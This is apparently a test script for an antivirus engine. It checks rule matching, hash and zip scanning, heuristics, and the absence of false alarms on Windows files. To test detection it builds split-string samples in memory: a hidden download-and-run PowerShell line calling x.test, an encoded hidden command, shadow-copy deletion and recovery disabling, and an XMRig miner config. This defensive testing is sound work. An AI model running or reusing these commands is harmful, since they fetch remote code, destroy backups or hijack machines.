#requires -Version 5.1
# Copyright (C) 2026 BMJ Software
# YUMRAM is free software under the GNU GPL v3 or later (SPDX: GPL-3.0-or-later). See LICENSE. No warranty.
# 5.27.6: YUMRAM's own scan engine - rule language, hashes, zip archives, folder scan, no false alarm on Windows files.
# Uses harmless marker strings (the EICAR test file only in memory: Defender would remove it from disk).
$ErrorActionPreference='Stop'
Set-StrictMode -Version Latest
$repoRoot=Split-Path -Parent $PSScriptRoot
function Assert-That([bool]$Condition,[string]$Message){ if(-not $Condition){ throw "FAIL: $Message" } }
. (Join-Path $repoRoot 'App\Bootstrap.ps1'); Initialize-YumConfig
$e=Initialize-YumScanEngine -Force
Assert-That ($e.RuleCount -ge 2) 'The built-in EICAR rule and YUMRAM''s own rules load.'
$eicar='X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
Assert-That (@($e.ScanBytes('eicar.com',[Text.Encoding]::ASCII.GetBytes($eicar)) | Where-Object { $_.Threat -eq 'EICAR_Test_File' }).Count -eq 1) 'The EICAR test file is found.'
Assert-That (@($e.ScanBytes('eicar.txt',[Text.Encoding]::ASCII.GetBytes('x'+$eicar))).Count -eq 0) 'EICAR is only EICAR at offset 0.'

$t=New-Object YumScan.Engine
$t.LoadRulesText(@'
import "pe"
rule HexJump { strings: $h = { 4D 5A ?? 00 [2-6] 50 45 ( 00 | 01 ) 00 } condition: $h at 0 }
rule Words { strings: $a = "evil" nocase fullword $b = "payload" wide condition: all of them and filesize < 1KB }
rule Counts { strings: $x = "AAAA" condition: #x >= 3 and @x[1] == 0 }
rule ReadI { condition: uint16(0) == 0x5A4D and uint32be(4) == 0x50450001 }
rule Rx { strings: $r = /https?:\/\/[a-z]+\.example\.com\/gate\.php/ condition: $r }
private rule Base { strings: $m = "YUMRAM-ZIP-MARKER-7f3a" condition: $m }
rule Ref { condition: Base and not Counts }
rule PeMod { condition: pe.version_info["CompanyName"] == "x" }
rule Some { strings: $a1 = "one" $a2 = "two" $a3 = "three" condition: 2 of ($a*) }
rule Nib { strings: $n = { 4? 5A 90 } condition: $n }
'@,'test.yar')
Assert-That ($t.RuleCount -eq 10 -and $t.Report.Skipped -eq 1) ("9 test rules + EICAR load; a rule using a feature not built yet (pe.version_info) is skipped, not guessed ({0} loaded, {1} skipped)." -f $t.RuleCount,$t.Report.Skipped)
function Find-Threat([byte[]]$Bytes){ return @($t.ScanBytes('x',$Bytes) | ForEach-Object { $_.Threat }) }
$a=[Text.Encoding]::ASCII; $u=[Text.Encoding]::Unicode
Assert-That ((Find-Threat ([byte[]](0x4D,0x5A,0x90,0x00,1,2,3,0x50,0x45,0x01,0x00))) -contains 'HexJump') 'Hex: wildcard, jump and alternative.'
Assert-That (-not ((Find-Threat ([byte[]](0x4D,0x5A,0x90,0x00,0x50,0x45,0x00,0x01,0x00))) -contains 'HexJump')) 'Hex: a jump shorter than allowed does not match.'
Assert-That ((Find-Threat ([byte[]](0x4D,0x5A,0x90,0x00,0x50,0x45,0x00,0x01,0x00))) -contains 'ReadI') 'uint16 / uint32be reads.'
Assert-That ((Find-Threat ($a.GetBytes('the EVIL thing ')+$u.GetBytes('payload'))) -contains 'Words') 'nocase, fullword and wide strings.'
Assert-That (-not ((Find-Threat ($a.GetBytes('devilish ')+$u.GetBytes('payload'))) -contains 'Words')) 'fullword: part of a longer word does not count.'
Assert-That ((Find-Threat ($a.GetBytes('AAAAxxAAAAyyAAAA'))) -contains 'Counts') 'String counts and offsets.'
Assert-That ((Find-Threat ($a.GetBytes('get http://bad.example.com/gate.php now'))) -contains 'Rx') 'Regex strings.'
Assert-That ((Find-Threat ($a.GetBytes('one and three'))) -contains 'Some') '"2 of ($a*)".'
Assert-That ((Find-Threat ([byte[]](0x47,0x5A,0x90))) -contains 'Nib') 'Nibble wildcards.'
$hit=@($t.ScanBytes('m',$a.GetBytes('..YUMRAM-ZIP-MARKER-7f3a..')))
Assert-That ((@($hit | ForEach-Object { $_.Threat }) -contains 'Ref') -and -not (@($hit | ForEach-Object { $_.Threat }) -contains 'Base')) 'Private rules work through references and are never reported themselves.'
Assert-That (@(Find-Threat ($a.GetBytes('hello world'))).Count -eq 0) 'A clean file matches nothing.'

# pe / math / hash modules, loops and "undefined" on files that are not programs.
$m=New-Object YumScan.Engine
$m.LoadRulesText(@'
import "pe"
import "math"
rule IsPe { condition: pe.is_pe and pe.number_of_sections >= 3 and pe.entry_point > 0 }
rule Dll { condition: pe.is_dll() }
rule TextSec { condition: for any section in pe.sections : ( section.name == ".text" and section.raw_data_size > 0 ) }
rule TextIdx { condition: for any i in (0..pe.number_of_sections - 1) : ( pe.sections[i].name startswith ".te" ) }
rule Ent { condition: math.entropy(0, filesize) > 2.5 }
rule ForOf { strings: $a = "This program" $b = "cannot be run" condition: for all of ($a, $b) : ( $ in (0..512) ) }
rule NotPe { condition: not pe.is_pe }
rule UndefOr { condition: pe.number_of_sections > 100 or filesize > 10 }
rule UndefAlone { condition: pe.number_of_sections > 0 }
'@,'mod.yar')
Assert-That ($m.Report.Skipped -eq 0) ('Module rules load: ' + ($m.Report.Problems -join '; '))
$k=@($m.ScanFile((Join-Path $env:windir 'System32\kernel32.dll')) | ForEach-Object { $_.Threat })
foreach($want in 'IsPe','Dll','TextSec','TextIdx','Ent','ForOf','UndefOr','UndefAlone'){ Assert-That ($k -contains $want) ("kernel32.dll: rule {0} (got {1})." -f $want,($k -join ',')) }
Assert-That (-not ($k -contains 'NotPe')) 'kernel32.dll is a program.'
$w=@($m.ScanFile((Join-Path $env:windir 'win.ini')) | ForEach-Object { $_.Threat })
Assert-That (($w -contains 'NotPe') -and ($w -contains 'UndefOr') -and -not ($w -contains 'UndefAlone') -and -not ($w -contains 'IsPe')) ("win.ini: pe.* is undefined, 'or' still works (got {0})." -f ($w -join ','))

$box=Join-Path $env:TEMP ('yumscan-'+[guid]::NewGuid().ToString('N')); New-Item -ItemType Directory $box | Out-Null
try{
    # Hash layer.
    $f1=Join-Path $box 'sample.bin'; [IO.File]::WriteAllText($f1,'YUMRAM hash-layer test file')
    $sha=(Get-FileHash -LiteralPath $f1 -Algorithm SHA256).Hash.ToLowerInvariant()
    $hf=Join-Path $box 'test.hsb'; [IO.File]::WriteAllLines($hf,[string[]]@(('{0}:*:YUMRAM.Test.Hash:73' -f $sha)))
    $t.LoadHashFile($hf)
    Assert-That (@($t.ScanFile($f1) | Where-Object { $_.Threat -eq 'YUMRAM.Test.Hash' -and $_.Layer -eq 'hash' }).Count -eq 1) 'A file whose SHA-256 is listed is found.'
    # Zip layer.
    Add-Type -AssemblyName System.IO.Compression,System.IO.Compression.FileSystem
    $zd=Join-Path $box 'z'; New-Item -ItemType Directory $zd | Out-Null; [IO.File]::WriteAllText((Join-Path $zd 'inner.txt'),'..YUMRAM-ZIP-MARKER-7f3a..')
    $zip=Join-Path $box 'pack.zip'; [IO.Compression.ZipFile]::CreateFromDirectory($zd,$zip)
    $zh=@($t.ScanFile($zip))
    Assert-That (@($zh | Where-Object { $_.Threat -eq 'Ref' -and $_.Path -like '*pack.zip>inner.txt' }).Count -eq 1) 'A file inside a zip is found and named.'
    # Folder scan with progress.
    $sh=[hashtable]::Synchronized(@{Cancel=$false;Found=[Collections.ArrayList]::Synchronized((New-Object Collections.ArrayList))})
    $t.ScanTree([string[]]@($box),$sh,[string[]]@())
    Assert-That ([int]$sh.Files -ge 4 -and @($sh.Found).Count -ge 2) ("Folder scan counts files and collects finds ({0} files, {1} found)." -f $sh.Files,@($sh.Found).Count)
}finally{ Remove-Item -LiteralPath $box -Recurse -Force -ErrorAction SilentlyContinue }

# Heuristics (layer 4). Samples live only in memory and their words are split, so nothing on disk looks like malware.
$hz=New-Object YumScan.Engine; $A=[Text.Encoding]::ASCII; $ps='pow'+'ershell'; $mz=[byte[]](@(0x4D,0x5A)+(,0)*200)
function Get-HeurThreat([string]$Name,[byte[]]$Bytes){ $h=@($hz.ScanBytes($Name,$Bytes) | Where-Object { $_.Layer -eq 'heuristic' }); if($h.Count){ $h[0].Threat }else{ '' } }
Assert-That ((Get-HeurThreat 'invoice.pdf.exe' $mz) -eq 'Heuristic.NameTrick.DoubleExtension') 'A program named like a document is suspicious.'
Assert-That ((Get-HeurThreat ('photo'+[char]0x202E+'gpj.exe') $mz) -eq 'Heuristic.NameTrick.RightToLeft') 'A right-to-left trick in a file name is suspicious.'
Assert-That ((Get-HeurThreat 'invoice.pdf.txt' $A.GetBytes('text')) -eq '') 'A plain text file with a dotted name is not.'
Assert-That ((Get-HeurThreat 'run.bat' $A.GetBytes($ps+' -nop -w hid'+'den -c "IE'+'X (New-Object Net.Web'+'Client).Download'+'String(''http://x.test/a'')"')) -eq 'Heuristic.Suspicious.Script') 'A hidden download-and-run one-liner is suspicious.'
Assert-That ((Get-HeurThreat 'enc.cmd' $A.GetBytes($ps+' -NoProfile -WindowStyle Hid'+'den -e'+'nc '+('QQBCAEMA'*10))) -eq 'Heuristic.Suspicious.Script') 'A hidden encoded PowerShell command is suspicious.'
Assert-That ((Get-HeurThreat 'wipe.bat' $A.GetBytes('vss'+'admin dele'+'te shad'+'ows /all /quiet'+"`r`n"+'bcd'+'edit /set {default} recovery'+'enabled no')) -eq 'Heuristic.Suspicious.Script') 'Deleting shadow copies and recovery is suspicious.'
Assert-That ((Get-HeurThreat 'install.ps1' $A.GetBytes('irm https://get.scoop.sh | i'+'ex')) -eq '') 'A well-known installer one-liner alone is not suspicious.'
Assert-That ((Get-HeurThreat 'admin.ps1' $A.GetBytes("Invoke-WebRequest -Uri `$u -OutFile `$f`r`nStart-Process `$f -Wait")) -eq '') 'Downloading on one line and starting on another is not suspicious.'
Assert-That ((Get-HeurThreat 'tool.ps1' $A.GetBytes('$rx=''(?i)\bcert'+'util(\.exe)?\b.*-url'+'cache|\bmsh'+'ta\b.*http''; iwr $u | i'+'ex')) -eq '') 'A detection pattern listing these commands is not a command.'
Assert-That ((Get-HeurThreat 'run2.bat' $A.GetBytes($ps+' -nop -w hid'+'den -c IE'+'X (New-Object Net.Web'+'Client).Download'+'String($u) # (?i) \b ||||||||||')) -eq 'Heuristic.Suspicious.Script') 'Pattern-looking junk tacked onto a malicious line does not hide it.'
$hz.UseHeuristics=$false
Assert-That ((Get-HeurThreat 'invoice.pdf.exe' $mz) -eq '') 'Heuristics can be switched off.'

# No false alarm on Windows' own programs (a sample; the full check is Tools\Compare-ScanEngines.ps1 -Clean).
# 5.27.9: a copy of YUMRAM's own rules (or any YARA rule set) is not malware - it lists the words malware contains. A file
# with those words outside a rule definition is still caught.
$own=[IO.File]::ReadAllBytes((Join-Path $repoRoot 'Core\Rules\yumram-own.yar'))
$e2=New-Object YumScan.Engine; $e2.LoadRulesText([Text.Encoding]::UTF8.GetString($own),'own')
Assert-That (@($e2.ScanBytes('copy.yar',$own)).Count -ge 1) 'Without the rule-file check the copy would match (the test is meaningful).'
$tmpRules=Join-Path $env:TEMP ('yum-own-rules-'+[guid]::NewGuid().ToString('N')+'.yar'); [IO.File]::WriteAllBytes($tmpRules,$own)
try{ Assert-That (@($e2.ScanFile($tmpRules)).Count -eq 0) 'A copy of YUMRAM''s own rules is not flagged.' }finally{ Remove-Item -LiteralPath $tmpRules -Force -ErrorAction SilentlyContinue }
$miner=Join-Path $env:TEMP ('yum-miner-'+[guid]::NewGuid().ToString('N')+'.json'); [IO.File]::WriteAllText($miner,('{"url":"strat'+'um+tcp://pool.example:3333","donate'+'-level":1,"algo":"rand'+'omx","agent":"xm'+'rig"}'))   # built at run time so this test file never looks like a miner itself
try{ $mh=@($e2.ScanFile($miner)); Assert-That ($mh.Count -eq 1 -and $mh[0].Threat -eq 'Miner_XMRig_HiddenConfig') ('A real miner config is still caught, under the miner''s name: ' + (($mh | ForEach-Object { $_.Threat }) -join ',')) }finally{ Remove-Item -LiteralPath $miner -Force -ErrorAction SilentlyContinue }
Assert-That (-not [YumScan.Engine]::LooksLikeRuleSource([Text.Encoding]::ASCII.GetBytes("MZ`0`0rule X {`ncondition: true"),20)) 'A program is never treated as a rule file.'
$sh=[hashtable]::Synchronized(@{Cancel=$false})
$sample=@(Get-ChildItem (Join-Path $env:windir 'System32') -Filter *.exe -File | Select-Object -First 150 | ForEach-Object { $_.FullName })
$r=Invoke-YumOwnScan -Targets $sample -Shared $sh
Assert-That (@($r.Found).Count -eq 0) ('No false alarm on 150 Windows programs: ' + ((@($r.Found) | ForEach-Object { '{0} {1}' -f $_.Path,$_.Threat }) -join '; '))
Write-Host ('ScanEngineTest passed: rule language, hashes, zip, folder scan; {0} Windows programs clean in {1} s.' -f $r.Files,$r.Seconds)
